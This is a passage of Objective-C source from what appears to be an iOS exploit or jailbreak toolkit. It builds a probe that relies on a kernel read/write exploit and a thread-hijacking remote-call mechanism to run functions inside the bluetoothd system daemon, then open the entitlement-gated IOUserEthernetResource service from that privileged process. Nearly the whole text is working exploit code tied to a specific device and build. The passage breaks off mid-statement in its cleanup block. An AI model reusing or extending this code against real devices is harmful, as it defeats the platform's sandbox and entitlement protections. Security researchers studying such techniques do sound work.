#import "CNDPhysicalBluetoothIOUserEthernetBrokerProbe.h"
#import "CNDPhysicalBluetoothIOUserEthernetSelectorProbe.h"

#import "../TaskRop/RemoteCall.h"
#import "../kexploit/CNDLabKernelProvider.h"
#import "../kexploit/kexploit_opa334.h"
#import "../kexploit/kutils.h"
#import "../kexploit/offsets.h"

#import <CoreBluetooth/CoreBluetooth.h>
#import <IOKit/IOCFSerialize.h>
#import <IOKit/IOKitLib.h>

#include <dlfcn.h>
#include <errno.h>
#include <mach/mach.h>
#include <mach/mach_time.h>
#include <mach/vm_param.h>
#include <mach-o/loader.h>
#include <net/if.h>
#include <netinet/in.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/sockio.h>
#include <sys/sysctl.h>
#include <unistd.h>

#define CND_BT_BROKER_PRODUCT "iPhone17,2"
#define CND_BT_BROKER_BUILD "23A341"
#define CND_BT_BROKER_PROCESS "bluetoothd"
#define CND_BT_BROKER_SERVICE "IOUserEthernetResource"
#define CND_BT_BROKER_TIMEOUT_MS 15000
#define CND_BT_BROKER_CALL_TIMEOUT_MS 2000
#define CND_BT_BROKER_PROVOKER_OBSERVE_MS 1500
#define CND_BT_BROKER_AUTHORIZATION_TIMEOUT_MS 30000

static const uint64_t CNDPhysicalBluetoothBrokerUnslidKernelBase =
    UINT64_C(0xfffffff007004000);

static volatile int32_t gCNDPhysicalBluetoothBrokerProbeRunning;
static volatile int32_t gCNDPhysicalBluetoothSelectorProbeRunning;

static NSString *CNDPhysicalBluetoothBrokerAuthorizationName(
    CBManagerAuthorization authorization)
{
    switch (authorization) {
        case CBManagerAuthorizationNotDetermined: return @"not-determined";
        case CBManagerAuthorizationRestricted: return @"restricted";
        case CBManagerAuthorizationDenied: return @"denied";
        case CBManagerAuthorizationAllowedAlways: return @"allowed-always";
    }
    return @"unknown";
}

static NSString *CNDPhysicalBluetoothBrokerStateName(CBManagerState state)
{
    switch (state) {
        case CBManagerStateUnknown: return @"unknown";
        case CBManagerStateResetting: return @"resetting";
        case CBManagerStateUnsupported: return @"unsupported";
        case CBManagerStateUnauthorized: return @"unauthorized";
        case CBManagerStatePoweredOff: return @"powered-off";
        case CBManagerStatePoweredOn: return @"powered-on";
    }
    return @"unknown-value";
}

@interface CNDPhysicalBluetoothBrokerStateHandshake : NSObject
    <CBCentralManagerDelegate> {
    dispatch_queue_t _queue;
    dispatch_semaphore_t _stateSemaphore;
    CBCentralManager *_manager;
    NSString *_phase;
    BOOL _queued;
    BOOL _workerStarted;
    BOOL _workerFinished;
    BOOL _managerCreated;
    BOOL _stateCallbackObserved;
    BOOL _stateTimedOut;
    BOOL _managerReleased;
    CBManagerAuthorization _authorizationBefore;
    CBManagerAuthorization _authorizationAtCallback;
    CBManagerAuthorization _authorizationAfter;
    CBManagerState _stateAtCallback;
    NSTimeInterval _queuedAt;
    NSTimeInterval _managerCreatedAt;
    NSTimeInterval _stateCallbackAt;
    NSTimeInterval _managerReleasedAt;
}
- (instancetype)initWithPhase:(NSString *)phase;
- (void)queueStateHandshake;
- (NSDictionary<NSString *, id> *)finishAndSnapshotWithWaitMS:(int)waitMS;
@end

@implementation CNDPhysicalBluetoothBrokerStateHandshake

- (instancetype)initWithPhase:(NSString *)phase
{
    self = [super init];
    if (self) {
        _queue = dispatch_queue_create(
            "com.zeroxjf.cyanide.bluetooth-broker-bootstrap",
            DISPATCH_QUEUE_SERIAL);
        _stateSemaphore = dispatch_semaphore_create(0);
        _phase = [phase copy] ?: @"unknown";
        _authorizationBefore = [CBManager authorization];
        _authorizationAtCallback = _authorizationBefore;
        _authorizationAfter = _authorizationBefore;
        _stateAtCallback = CBManagerStateUnknown;
    }
    return self;
}

- (void)centralManagerDidUpdateState:(CBCentralManager *)central
{
    @synchronized (self) {
        _stateCallbackObserved = YES;
        _stateAtCallback = central.state;
        _authorizationAtCallback = [CBManager authorization];
        _stateCallbackAt = [NSDate date].timeIntervalSince1970;
    }
    dispatch_semaphore_signal(_stateSemaphore);
}

- (void)queueStateHandshake
{
    @synchronized (self) {
        if (_queued) return;
        _queued = YES;
        _queuedAt = [NSDate date].timeIntervalSince1970;
    }

    /* The callback that invokes this method runs between AST_GUARD arming and
     * the first exception receive during bootstrap. Keep it nonblocking:
     * CoreBluetooth manager construction and its state callback both run on
     * this private queue. The manager requests no scan or peripheral action. */
    dispatch_async(_queue, ^{
        @autoreleasepool {
            @synchronized (self) {
                _workerStarted = YES;
            }
            CBCentralManager *manager = [[CBCentralManager alloc]
                initWithDelegate:self
                queue:_queue
                options:@{ CBCentralManagerOptionShowPowerAlertKey: @NO }];
            @synchronized (self) {
                _manager = manager;
                _managerCreated = manager != nil;
                _managerCreatedAt = [NSDate date].timeIntervalSince1970;
                _workerFinished = YES;
            }
        }
    });
}

- (NSDictionary<NSString *, id> *)finishAndSnapshotWithWaitMS:(int)waitMS
{
    BOOL queued = NO;
    @synchronized (self) {
        queued = _queued;
    }
    if (queued) {
        long waitResult = dispatch_semaphore_wait(
            _stateSemaphore,
            dispatch_time(DISPATCH_TIME_NOW,
                (int64_t)MAX(waitMS, 1) * NSEC_PER_MSEC));
        if (waitResult != 0) {
            @synchronized (self) {
                _stateTimedOut = YES;
            }
        }

        /* Manager teardown is ordered behind construction and any already
         * enqueued delegate callback. No scan or connection needs cancelling. */
        dispatch_sync(_queue, ^{
            CBCentralManager *manager = nil;
            @synchronized (self) {
                manager = _manager;
            }
            if (manager) {
                manager.delegate = nil;
            }
            @synchronized (self) {
                _manager = nil;
                _managerReleased = manager != nil;
                _managerReleasedAt = [NSDate date].timeIntervalSince1970;
                _authorizationAfter = [CBManager authorization];
            }
        });
    }

    @synchronized (self) {
        return @{
            @"type": @"corebluetooth-state-handshake",
            @"phase": _phase ?: @"unknown",
            @"queued": @(_queued),
            @"workerStarted": @(_workerStarted),
            @"workerFinished": @(_workerFinished),
            @"managerCreated": @(_managerCreated),
            @"stateCallbackObserved": @(_stateCallbackObserved),
            @"stateTimedOut": @(_stateTimedOut),
            @"managerReleased": @(_managerReleased),
            @"authorizationBefore":
                CNDPhysicalBluetoothBrokerAuthorizationName(
                    _authorizationBefore),
            @"authorizationAtCallback":
                CNDPhysicalBluetoothBrokerAuthorizationName(
                    _authorizationAtCallback),
            @"authorizationAfter":
                CNDPhysicalBluetoothBrokerAuthorizationName(
                    _authorizationAfter),
            @"stateAtCallback":
                CNDPhysicalBluetoothBrokerStateName(_stateAtCallback),
            @"queuedAt": @(_queuedAt),
            @"managerCreatedAt": @(_managerCreatedAt),
            @"stateCallbackAt": @(_stateCallbackAt),
            @"managerReleasedAt": @(_managerReleasedAt),
            @"coreBluetoothStateHandshakeRequested": @YES,
            @"scanRequested": @NO,
            @"peripheralConnectionRequested": @NO,
            @"pairingRequested": @NO,
            @"radioToggleRequested": @NO,
            @"persistentMutationRequested": @NO,
        };
    }
}

@end

static void CNDPhysicalBluetoothBrokerQueueBootstrapProvoker(void *context)
{
    @autoreleasepool {
        CNDPhysicalBluetoothBrokerStateHandshake *provoker =
            (__bridge CNDPhysicalBluetoothBrokerStateHandshake *)context;
        [provoker queueStateHandshake];
    }
}

static NSString *CNDPhysicalBluetoothBrokerSysctlString(const char *name)
{
    char value[128] = {0};
    size_t length = sizeof(value);
    if (sysctlbyname(name, value, &length, NULL, 0) != 0 || !value[0]) {
        return @"";
    }
    return [NSString stringWithUTF8String:value] ?: @"";
}

static NSString *CNDPhysicalBluetoothBrokerHex(uint64_t value)
{
    return [NSString stringWithFormat:@"0x%016llx",
        (unsigned long long)value];
}

static NSDictionary<NSString *, id> *
CNDPhysicalBluetoothBrokerSnapshotDictionary(
    const RemoteCallDebugSnapshot *snapshot)
{
    if (!snapshot) return @{};
    return @{
        @"hasLocalState": @(snapshot->hasLocalState),
        @"success": @(snapshot->success),
        @"labBackend": @(snapshot->labBackend),
        @"pid": @(snapshot->pid),
        @"proc": CNDPhysicalBluetoothBrokerHex(snapshot->procAddr),
        @"task": CNDPhysicalBluetoothBrokerHex(snapshot->taskAddr),
        @"stableCalls": @(snapshot->stableCalls),
        @"stableFailures": @(snapshot->stableFailures),
        @"ioFailures": @(snapshot->ioFailures),
        @"identityBootstrapRequested": @(
            snapshot->identityBootstrapRequested),
        @"identityMessageValid": @(snapshot->identityMessageValid),
        @"identityThreadRightExact": @(
            snapshot->identityThreadRightExact),
        @"identityTaskRightExact": @(
            snapshot->identityTaskRightExact),
        @"identityHandlerRetained": @(
            snapshot->identityHandlerRetained),
        @"identityInitialConversionSucceeded": @(
            snapshot->identityInitialConversionSucceeded),
        @"identityInitialReplySucceeded": @(
            snapshot->identityInitialReplySucceeded),
        @"identityPACFallbackCount": @(
            snapshot->identityPACFallbackCount),
        @"identityPACFallbackFailures": @(
            snapshot->identityPACFallbackFailures),
        @"identityReceiveAttempted": @(
            snapshot->identityReceiveAttempted),
        @"identityReceiveResult": @(
            snapshot->identityReceiveResult),
        @"firstExceptionTimeoutArmedThreadCount": @(
            snapshot->firstExceptionTimeoutArmedThreadCount),
        @"firstExceptionTimeoutLiveThreadCount": @(
            snapshot->firstExceptionTimeoutLiveThreadCount),
        @"firstExceptionTimeoutGuardSetThreadCount": @(
            snapshot->firstExceptionTimeoutGuardSetThreadCount),
        @"stackArgumentCalls": @(snapshot->stackArgumentCalls),
        @"stackArgumentWordsStaged": @(
            snapshot->stackArgumentWordsStaged),
        @"stackArgumentFailures": @(snapshot->stackArgumentFailures),
        @"stackArgumentRestoreFailures": @(
            snapshot->stackArgumentRestoreFailures),
        @"lastStableCall": [NSString stringWithUTF8String:
            snapshot->lastStableCall] ?: @"",
        @"lastStableFailure": [NSString stringWithUTF8String:
            snapshot->lastStableFailure] ?: @"",
        @"lastStableFailureReason": [NSString stringWithUTF8String:
            snapshot->lastStableFailureReason] ?: @"",
    };
}

static BOOL CNDPhysicalBluetoothBrokerIdentitySnapshotValid(
    const RemoteCallDebugSnapshot *snapshot)
{
    return snapshot && snapshot->hasLocalState && snapshot->success &&
        !snapshot->labBackend && snapshot->pid > 1 &&
        snapshot->procAddr != 0 && snapshot->taskAddr != 0 &&
        snapshot->identityBootstrapRequested &&
        snapshot->identityMessageValid &&
        snapshot->identityThreadRightExact &&
        snapshot->identityTaskRightExact &&
        snapshot->identityHandlerRetained &&
        snapshot->identityInitialConversionSucceeded &&
        snapshot->identityInitialReplySucceeded;
}

static void CNDPhysicalBluetoothBrokerPersist(
    NSMutableDictionary<NSString *, id> *report)
{
    report[@"completedAt"] = @([[NSDate date] timeIntervalSince1970]);
    NSArray<NSString *> *documents = NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES);
    NSString *directory = documents.firstObject ?: NSTemporaryDirectory();
    NSString *path = [directory stringByAppendingPathComponent:
        @"CNDPhysicalBluetoothIOUserEthernetBrokerProbe.json"];
    report[@"reportPath"] = path;
    NSData *data = [NSJSONSerialization dataWithJSONObject:report
        options:NSJSONWritingPrettyPrinted | NSJSONWritingSortedKeys
        error:nil];
    report[@"reportSaved"] = @(data && [data writeToFile:path
        options:NSDataWritingAtomic error:nil]);
}

static NSDictionary<NSString *, id> *
CNDPhysicalBluetoothIOUserEthernetBrokerProbeRunOnce(void)
{
    pid_t callerPID = getpid();
    NSMutableDictionary<NSString *, id> *report = [@{
        @"schema": @"com.zeroxjf.cyanide.physical-bluetooth-iouserethernet-broker-probe",
        @"schemaVersion": @5,
        @"evidenceClass": @"implemented",
        @"claimScope":
            @"bounded bluetoothd entitlement-backed IOUserEthernetResource open and target-resident service/class/registry validation only",
        @"productType": CNDPhysicalBluetoothBrokerSysctlString("hw.machine"),
        @"productBuildVersion": CNDPhysicalBluetoothBrokerSysctlString(
            "kern.osversion"),
        @"kernelUUID": CNDPhysicalBluetoothBrokerSysctlString("kern.uuid"),
        @"bootSessionUUID": CNDPhysicalBluetoothBrokerSysctlString(
            "kern.bootsessionuuid"),
        @"callerPID": @(callerPID),
        @"targetProcess": @CND_BT_BROKER_PROCESS,
        @"serviceClass": @CND_BT_BROKER_SERVICE,
        @"krwLifecycleOwner": @"SettingsViewController",
        @"krwLifecyclePolicy": @"shared-tweak-lifecycle",
        @"remoteCallTransport": @"identity-bootstrap-original-thread-only-with-post-arm-provoker",
        @"bootstrapProvokerRequired": @YES,
        @"bootstrapProvokerType": @"post-arm-corebluetooth-state-handshake",
        @"coreBluetoothAuthorizationRequired": @YES,
        @"scanRequested": @NO,
        @"peripheralConnectionRequested": @NO,
        @"pairingRequested": @NO,
        @"radioToggleRequested": @NO,
        @"remoteCallPublicRightTransferAPIUsed": @NO,
        @"connectionExportAttempted": @NO,
        @"targetTaskControlRequired": @NO,
        @"targetResidentValidationOnly": @YES,
        @"kernelReadUsedDirectlyByProbe": @NO,
        @"kernelWriteUsedDirectlyByProbe": @NO,
        @"kernelReadWriteUsedByRemoteCall": @YES,
        @"kernelCallUsed": @NO,
        @"externalMethodSelectorInvoked": @NO,
        @"kcall1Used": @NO,
        @"providerUsed": @NO,
        @"forgedTaskPortUsed": @NO,
        @"newExecutableMappingUsed": @NO,
        @"dylibInjected": @NO,
        @"persistentMutation": @NO,
        @"startedAt": @([[NSDate date] timeIntervalSince1970]),
    } mutableCopy];

    NSString *supportReason = nil;
    if (!CNDPhysicalBluetoothIOUserEthernetBrokerProbeIsSupported(
            &supportReason)) {
        report[@"result"] = @"refused-unsupported-environment";
        report[@"failureStage"] = @"environment";
        report[@"message"] = supportReason ?: @"Unsupported environment.";
        CNDPhysicalBluetoothBrokerPersist(report);
        return [report copy];
    }

    CBManagerAuthorization authorizationBefore = [CBManager authorization];
    report[@"coreBluetoothAuthorizationBefore"] =
        CNDPhysicalBluetoothBrokerAuthorizationName(authorizationBefore);
    if (authorizationBefore == CBManagerAuthorizationNotDetermined) {
        CNDPhysicalBluetoothBrokerStateHandshake *authorizationRequest =
            [[CNDPhysicalBluetoothBrokerStateHandshake alloc]
                initWithPhase:@"authorization-preflight"];
        [authorizationRequest queueStateHandshake];
        NSDictionary<NSString *, id> *authorizationSnapshot =
            [authorizationRequest finishAndSnapshotWithWaitMS:
                CND_BT_BROKER_AUTHORIZATION_TIMEOUT_MS];
        CBManagerAuthorization authorizationAfter = [CBManager authorization];
        report[@"authorizationPreflight"] = authorizationSnapshot;
        report[@"coreBluetoothAuthorizationAfter"] =
            CNDPhysicalBluetoothBrokerAuthorizationName(authorizationAfter);
        report[@"authorizationGatePassed"] = @NO;
        report[@"cleanupComplete"] = @(
            [authorizationSnapshot[@"managerReleased"] boolValue]);
        report[@"evidenceClass"] = @"not-run";
        report[@"failureStage"] = @"bluetooth-authorization";
        if (authorizationAfter == CBManagerAuthorizationAllowedAlways) {
            report[@"result"] =
                @"refused-bluetooth-authorization-established-rerun";
            report[@"message"] =
                @"Bluetooth permission was established. Rerun the probe so authorization and the post-arm wake are separate evidence.";
        } else if (authorizationAfter == CBManagerAuthorizationDenied ||
            authorizationAfter == CBManagerAuthorizationRestricted) {
            report[@"result"] = @"refused-bluetooth-authorization-denied";
            report[@"message"] =
                @"Bluetooth permission is denied or restricted; no RemoteCall session was armed.";
        } else {
            report[@"result"] = @"refused-bluetooth-authorization-timeout";
            report[@"message"] =
                @"Bluetooth permission remained undetermined; no RemoteCall session was armed.";
        }
        CNDPhysicalBluetoothBrokerPersist(report);
        return [report copy];
    }
    if (authorizationBefore != CBManagerAuthorizationAllowedAlways) {
        report[@"coreBluetoothAuthorizationAfter"] =
            CNDPhysicalBluetoothBrokerAuthorizationName(authorizationBefore);
        report[@"authorizationGatePassed"] = @NO;
        report[@"cleanupComplete"] = @YES;
        report[@"evidenceClass"] = @"not-run";
        report[@"result"] = @"refused-bluetooth-authorization-denied";
        report[@"failureStage"] = @"bluetooth-authorization";
        report[@"message"] =
            @"Bluetooth permission is denied or restricted; no RemoteCall session was armed.";
        CNDPhysicalBluetoothBrokerPersist(report);
        return [report copy];
    }
    report[@"coreBluetoothAuthorizationAfter"] =
        CNDPhysicalBluetoothBrokerAuthorizationName(authorizationBefore);
    report[@"authorizationGatePassed"] = @YES;

    report[@"kernelBase"] = CNDPhysicalBluetoothBrokerHex(g_kernel_base);
    report[@"kernelSlide"] = CNDPhysicalBluetoothBrokerHex(g_kernel_slide);
    report[@"t1sz"] = @(t1sz_boot);
    BOOL metadataValid = g_kernel_base != 0 && g_kernel_slide != 0 &&
        t1sz_boot > 0 && t1sz_boot < 64 &&
        g_kernel_base == CNDPhysicalBluetoothBrokerUnslidKernelBase +
            g_kernel_slide;
    report[@"offsetMetadataValid"] = @(metadataValid);
    if (!metadataValid) {
        report[@"result"] = @"refused-offset-metadata";
        report[@"failureStage"] = @"offset-metadata";
        CNDPhysicalBluetoothBrokerPersist(report);
        return [report copy];
    }

    BOOL sessionInitialized = NO;
    uint64_t remoteScratch = 0;
    io_service_t remoteService = MACH_PORT_NULL;
    io_connect_t remoteConnection = MACH_PORT_NULL;
    io_service_t targetConnectionService = MACH_PORT_NULL;
    BOOL remoteConnectionCreated = NO;
    BOOL targetConnectionServiceCreated = NO;
    NSString *failureStage = @"identity-bootstrap";
    BOOL bootstrapLivenessFailure = NO;

    CNDPhysicalBluetoothBrokerStateHandshake *bootstrapProvoker =
        [[CNDPhysicalBluetoothBrokerStateHandshake alloc]
            initWithPhase:@"post-arm-bootstrap"];
    int initResult =
        init_remote_call_identity_bootstrap_original_thread_only_with_provoker(
            CND_BT_BROKER_PROCESS,
            CND_BT_BROKER_TIMEOUT_MS,
            CNDPhysicalBluetoothBrokerQueueBootstrapProvoker,
            (__bridge void *)bootstrapProvoker);
    sessionInitialized = initResult == 0;
    RemoteCallInitFailure initFailure = remote_call_last_init_failure();
    report[@"remoteCallInitResult"] = @(initResult);
    report[@"remoteCallInitFailure"] = @(initFailure);
    report[@"remoteCallInitFailureDescription"] =
        [NSString stringWithUTF8String:remote_call_init_failure_description(
            initFailure)] ?: @"unknown";

    RemoteCallDebugSnapshot initialized = {0};
    (void)remote_call_copy_debug_snapshot(&initialized);
    report[@"afterInitialize"] =
        CNDPhysicalBluetoothBrokerSnapshotDictionary(&initialized);
    NSDictionary<NSString *, id> *bootstrapProvokerSnapshot =
        [bootstrapProvoker finishAndSnapshotWithWaitMS:
            CND_BT_BROKER_PROVOKER_OBSERVE_MS];
    report[@"bootstrapProvoker"] = bootstrapProvokerSnapshot;
    BOOL bootstrapStateCallbackObserved =
        [bootstrapProvokerSnapshot[@"stateCallbackObserved"] boolValue];
    BOOL bootstrapProvokerComplete =
        [bootstrapProvokerSnapshot[@"managerCreated"] boolValue] &&
        bootstrapStateCallbackObserved &&
        [bootstrapProvokerSnapshot[@"managerReleased"] boolValue] &&
        [bootstrapProvokerSnapshot[@"authorizationAfter"]
            isEqualToString:@"allowed-always"];
    report[@"bootstrapCoreBluetoothStateCallbackObserved"] =
        @(bootstrapStateCallbackObserved);
    report[@"bootstrapProvokerComplete"] = @(bootstrapProvokerComplete);
    bootstrapLivenessFailure =
        initFailure == RemoteCallInitFailureFirstExceptionTimeout &&
        initialized.identityReceiveAttempted &&
        initialized.identityReceiveResult == MACH_RCV_TIMED_OUT &&
        initialized.firstExceptionTimeoutArmedThreadCount == 1 &&
        initialized.firstExceptionTimeoutLiveThreadCount == 1 &&
        initialized.firstExceptionTimeoutGuardSetThreadCount == 1;
    report[@"bootstrapLivenessFailure"] = @(bootstrapLivenessFailure);
    report[@"bootstrapServicePathReachedWithoutSelectedThreadTrap"] = @(
        bootstrapLivenessFailure && bootstrapStateCallbackObserved);
    if (bootstrapLivenessFailure) {
        failureStage = @"identity-bootstrap-liveness";
    }
    if (!sessionInitialized ||
        !CNDPhysicalBluetoothBrokerIdentitySnapshotValid(&initialized)) {
        goto cleanup;
    }
    if (!bootstrapProvokerComplete) {
        failureStage = @"bootstrap-provoker-state-callback";
        goto cleanup;
    }

    uint64_t markerPID = do_remote_call_stable(
        CND_BT_BROKER_CALL_TIMEOUT_MS, "getpid",
        0, 0, 0, 0, 0, 0, 0, 0);
    RemoteCallDebugSnapshot afterMarker = {0};
    (void)remote_call_copy_debug_snapshot(&afterMarker);
    report[@"markerPID"] = @(markerPID);
    report[@"markerMatchedTargetPID"] = @(
        markerPID == (uint64_t)initialized.pid);
    report[@"afterMarker"] =
        CNDPhysicalBluetoothBrokerSnapshotDictionary(&afterMarker);
    failureStage = @"target-marker";
    if (markerPID != (uint64_t)initialized.pid ||
        !CNDPhysicalBluetoothBrokerIdentitySnapshotValid(&afterMarker) ||
        !remote_call_current_success()) {
        goto cleanup;
    }

    remoteScratch = do_remote_call_stable(
        CND_BT_BROKER_CALL_TIMEOUT_MS, "mmap",
        0, PAGE_SIZE, PROT_READ | PROT_WRITE,
        MAP_PRIVATE | MAP_ANON, (uint64_t)-1, 0, 0, 0);
    report[@"remoteScratch"] = CNDPhysicalBluetoothBrokerHex(remoteScratch);
    failureStage = @"remote-scratch";
    if (!remoteScratch || remoteScratch == UINT64_MAX ||
        !remote_call_current_success()) {
        goto cleanup;
    }

    /* A fresh anonymous mmap may still be only a virtual reservation. Touch
     * the single bounded scratch page from inside bluetoothd before asking
     * physical RemoteCall to map its backing VM object into Cyanide. */
    uint64_t remoteScratchPrefaultResult = do_remote_call_stable(
        CND_BT_BROKER_CALL_TIMEOUT_MS, "memset",
        remoteScratch, 0, PAGE_SIZE, 0, 0, 0, 0, 0);
    BOOL remoteScratchPrefaulted =
        remoteScratchPrefaultResult == remoteScratch &&
        remote_call_current_success();
    report[@"remoteScratchPrefaultLength"] = @(PAGE_SIZE);
    report[@"remoteScratchPrefaultResult"] =
        CNDPhysicalBluetoothBrokerHex(remoteScratchPrefaultResult);
    report[@"remoteScratchPrefaulted"] = @(remoteScratchPrefaulted);
    if (!remoteScratchPrefaulted) {
        failureStage = @"remote-scratch-prefault";
        goto cleanup;
    }

    static const char serviceName[] = CND_BT_BROKER_SERVICE;
    static const char taskSelfSymbol[] = "mach_task_self_";
    const uint64_t serviceNameAddress = remoteScratch;
    const uint64_t taskSelfNameAddress = remoteScratch + 0x100;
    const uint64_t connectionOutAddress = remoteScratch + 0x200;
    const uint64_t connectionServiceOutAddress = remoteScratch + 0x208;
    const uint64_t registryIDOutAddress = remoteScratch + 0x210;
    BOOL scratchPrepared = remote_write(
            serviceNameAddress, serviceName, sizeof(serviceName)) &&
        remote_write(taskSelfNameAddress, taskSelfSymbol,
            sizeof(taskSelfSymbol)) &&
        remote_write64(connectionOutAddress, 0) &&
        remote_write64(connectionServiceOutAddress, 0) &&
        remote_write64(registryIDOutAddress, 0);
    report[@"remoteScratchPrepared"] = @(scratchPrepared);
    if (!scratchPrepared || !remote_call_current_success()) {
        failureStage = @"remote-scratch-write";
        goto cleanup;
    }

    uint64_t remoteTaskSelfAddress = do_remote_call_stable(
        CND_BT_BROKER_CALL_TIMEOUT_MS, "dlsym",
        (uint64_t)(uintptr_t)RTLD_DEFAULT, taskSelfNameAddress,
        0, 0, 0, 0, 0, 0);
    mach_port_t remoteTaskSelf = MACH_PORT_NULL;
    BOOL remoteTaskSelfRead = remoteTaskSelfAddress != 0 &&
        remote_read(remoteTaskSelfAddress, &remoteTaskSelf,
            sizeof(remoteTaskSelf));
    report[@"remoteTaskSelfAddress"] =
        CNDPhysicalBluetoothBrokerHex(remoteTaskSelfAddress);
    report[@"remoteTaskSelf"] = @(remoteTaskSelf);
    report[@"remoteTaskSelfRead"] = @(remoteTaskSelfRead);
    failureStage = @"remote-task-self";
    if (!remoteTaskSelfRead || !MACH_PORT_VALID(remoteTaskSelf) ||
        !remote_call_current_success()) {
        goto cleanup;
    }

    uint64_t matching = do_remote_call_stable(
        CND_BT_BROKER_CALL_TIMEOUT_MS, "IOServiceMatching",
        serviceNameAddress, 0, 0, 0, 0, 0, 0, 0);
    uint64_t serviceValue = matching ? do_remote_call_stable(
        CND_BT_BROKER_CALL_TIMEOUT_MS, "IOServiceGetMatchingService",
        MACH_PORT_NULL, matching, 0, 0, 0, 0, 0, 0) : 0;
    remoteService = (io_service_t)serviceValue;
    report[@"remoteMatchingDictionary"] =
        CNDPhysicalBluetoothBrokerHex(matching);
    report[@"remoteService"] = @(remoteService);
    failureStage = @"remote-service";
    if (!matching || !MACH_PORT_VALID(remoteService) ||
        !remote_call_current_success()) {
        goto cleanup;
    }

    kern_return_t remoteOpenResult = (kern_return_t)do_remote_call_stable(
        CND_BT_BROKER_CALL_TIMEOUT_MS, "IOServiceOpen",
        remoteService, remoteTaskSelf, 0, connectionOutAddress,
        0, 0, 0, 0);
    remoteConnectionCreated = remoteOpenResult == KERN_SUCCESS;
    BOOL remoteConnectionRead = remote_read(
        connectionOutAddress, &remoteConnection, sizeof(remoteConnection));
    report[@"remoteOpenResult"] = @(remoteOpenResult);
    report[@"remoteConnection"] = @(remoteConnection);
    report[@"remoteConnectionRead"] = @(remoteConnectionRead);
    failureStage = @"remote-open";
    if (remoteOpenResult != KERN_SUCCESS || !remoteConnectionRead ||
        !MACH_PORT_VALID(remoteConnection) ||
        !remote_call_current_success()) {
        goto cleanup;
    }

    kern_return_t targetGetServiceResult =
        (kern_return_t)do_remote_call_stable(
            CND_BT_BROKER_CALL_TIMEOUT_MS, "IOConnectGetService",
            remoteConnection, connectionServiceOutAddress,
            0, 0, 0, 0, 0, 0);
    targetConnectionServiceCreated = targetGetServiceResult == KERN_SUCCESS;
    BOOL targetConnectionServiceRead = remote_read(
        connectionServiceOutAddress, &targetConnectionService,
        sizeof(targetConnectionService));
    report[@"targetIOConnectGetServiceResult"] = @(targetGetServiceResult);
    report[@"targetConnectionService"] = @(targetConnectionService);
    report[@"targetConnectionServiceRead"] = @(targetConnectionServiceRead);
    failureStage = @"target-connection-service";
    if (targetGetServiceResult != KERN_SUCCESS ||
        !targetConnectionServiceRead ||
        !MACH_PORT_VALID(targetConnectionService) ||
        !remote_call_current_success()) {
        goto cleanup;
    }

    boolean_t targetServiceConforms = (boolean_t)do_remote_call_stable(
        CND_BT_BROKER_CALL_TIMEOUT_MS, "IOObjectConformsTo",
        targetConnectionService, serviceNameAddress,
        0, 0, 0, 0, 0, 0);
    report[@"targetServiceConforms"] = @(targetServiceConforms != FALSE);
    failureStage = @"target-service-class";
    if (targetServiceConforms == FALSE || !remote_call_current_success()) {
        goto cleanup;
    }

    kern_return_t targetRegistryIDResult =
        (kern_return_t)do_remote_call_stable(
            CND_BT_BROKER_CALL_TIMEOUT_MS,
            "IORegistryEntryGetRegistryEntryID",
            targetConnectionService, registryIDOutAddress,
            0, 0, 0, 0, 0, 0);
    uint64_t targetRegistryID = targetRegistryIDResult == KERN_SUCCESS
        ? remote_read64(registryIDOutAddress) : 0;
    RemoteCallDebugSnapshot afterTargetValidation = {0};
    (void)remote_call_copy_debug_snapshot(&afterTargetValidation);
    BOOL targetValidation =
        targetRegistryIDResult == KERN_SUCCESS &&
        targetRegistryID != 0 && remote_call_current_success() &&
        CNDPhysicalBluetoothBrokerIdentitySnapshotValid(
            &afterTargetValidation);
    report[@"targetServiceRegistryIDResult"] = @(targetRegistryIDResult);
    report[@"targetServiceRegistryID"] =
        CNDPhysicalBluetoothBrokerHex(targetRegistryID);
    report[@"afterTargetValidation"] =
        CNDPhysicalBluetoothBrokerSnapshotDictionary(&afterTargetValidation);
    report[@"targetConnectionValidated"] = @(targetValidation);
    failureStage = @"target-service-registry-id";
    if (!targetValidation) {
        goto cleanup;
    }
    failureStage = @"cleanup";

cleanup: {
        kern_return_t targetConnectionServiceRelease =
            MACH_PORT_VALID(targetConnectionService)
            ? (sessionInitialized && remote_call_current_success()
                ? (kern_return_t)do_remote_call_stable(
                    CND_BT_BROKER_CALL_TIMEOUT_MS, "IOObjectRelease",
                    targetConnectionService, 0, 0, 0, 0, 0, 0, 0)
                : KERN_FAILURE)
            : (targetConnectionServiceCreated ? KERN_FAILURE : KERN_SUCCESS);
        report[@"targetConnectionServiceReleaseResult"] = @(
            targetConnectionServiceRelease);

        kern_return_t remoteConnectionClose = MACH_PORT_VALID(remoteConnection)
            ? (sessionInitialized && remote_call_current_success()
                ? (kern_return_t)do_remote_call_stable(
                    CND_BT_BROKER_CALL_TIMEOUT_MS, "IOServiceClose",
                    remoteConnection, 0, 0, 0, 0, 0, 0, 0)
                : KERN_FAILURE)
            : (remoteConnectionCreated ? KERN_FAILURE : KERN_SUCCESS);
        report[@"remoteConnectionCloseResult"] = @(remoteConnectionClose);

        kern_return_t remoteServiceRelease = MACH_PORT_VALID(remoteService)
            ? (sessionInitialized && remote_call_current_success()
                ? (kern_return_t)do_remote_call_stable(
                    CND_BT_BROKER_CALL_TIMEOUT_MS, "IOObjectRelease",
                    remoteService, 0, 0, 0, 0, 0, 0, 0)
                : KERN_FAILURE)
            : KERN_SUCCESS;
        report[@"remoteServiceReleaseResult"] = @(remoteServiceRelease);

        int64_t remoteScratchUnmap = remoteScratch &&
            remoteScratch != UINT64_MAX
            ? (sessionInitialized && remote_call_current_success()
                ? (int64_t)do_remote_call_stable(
                    CND_BT_BROKER_CALL_TIMEOUT_MS, "munmap",
                    remoteScratch, PAGE_SIZE, 0, 0, 0, 0, 0, 0)
                : -1)
            : 0;
        report[@"remoteScratchUnmapResult"] = @(remoteScratchUnmap);

        int destroyResult = sessionInitialized || remote_call_has_local_state()
            ? destroy_remote_call() : 0;
        BOOL remoteSessionClosed = !remote_call_has_local_state();
        report[@"remoteCallDestroyResult"] = @(destroyResult);
        report[@"remoteSessionClosed"] = @(remoteSessionClosed);
        report[@"callerPIDAtCompletion"] = @(getpid());
        report[@"callerIdentityStable"] = @(getpid() == callerPID);

        BOOL effectProved = [report[@"targetConnectionValidated"] boolValue];
        BOOL cleanupComplete =
